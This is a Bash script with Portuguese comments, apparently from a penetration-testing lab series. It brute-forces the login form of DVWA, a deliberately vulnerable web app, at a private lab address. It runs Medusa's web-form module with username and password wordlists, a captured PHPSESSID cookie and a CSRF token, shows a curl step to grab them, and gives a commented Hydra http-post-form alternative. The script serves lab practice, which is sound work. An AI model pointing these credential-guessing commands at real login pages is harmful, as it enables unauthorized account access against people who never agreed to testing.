#!/bin/bash
# ==========================================================
# 03_dvwa_bruteforce.sh
# Cenário 2: automação de tentativas no formulário de login
# web do DVWA (Damn Vulnerable Web Application) usando o
# módulo "web-form" do Medusa.
#
# Pré-requisito:
#  1. DVWA instalado/rodando (http://<ALVO>/dvwa) com o nível
#     de segurança definido como "low" em DVWA Security.
#  2. Capturar o cookie de sessão PHPSESSID válido (sem login)
#     e o valor do token CSRF, pois o form exige ambos.
# ==========================================================

set -e

ALVO="${1:-192.168.56.101}"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Alvo: $ALVO"
echo "[*] Antes de rodar, pegue um PHPSESSID válido:"
echo "    curl -s -c cookies.txt http://$ALVO/dvwa/login.php | grep user_token"
echo ""

# Ajuste PHPSESSID e user_token com os valores capturados acima
PHPSESSID="COLOQUE_AQUI"
USER_TOKEN="COLOQUE_AQUI"

echo "[*] Iniciando ataque de força bruta no formulário web do DVWA..."
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"username=^USER^&password=^PASS^&user_token=$USER_TOKEN&Login=Login" \
       -m COOKIE:"PHPSESSID=$PHPSESSID;security=low" \
       -t 4 -f -v 6

# Alternativa mais simples (e muito usada nesse tipo de lab): usar
# o Hydra para o módulo http-post-form, já que o Medusa web-form
# pode exigir mais ajustes finos de parsing de resposta:
#
# hydra -L ../wordlists/usuarios.txt -P ../wordlists/senhas.txt \
#   "$ALVO" http-post-form \
#   "/dvwa/login.php:username=^USER^&password=^PASS^&user_token=$USER_TOKEN&Login=Login:F=Login failed:H=Cookie: PHPSESSID=$PHPSESSID; security=low"
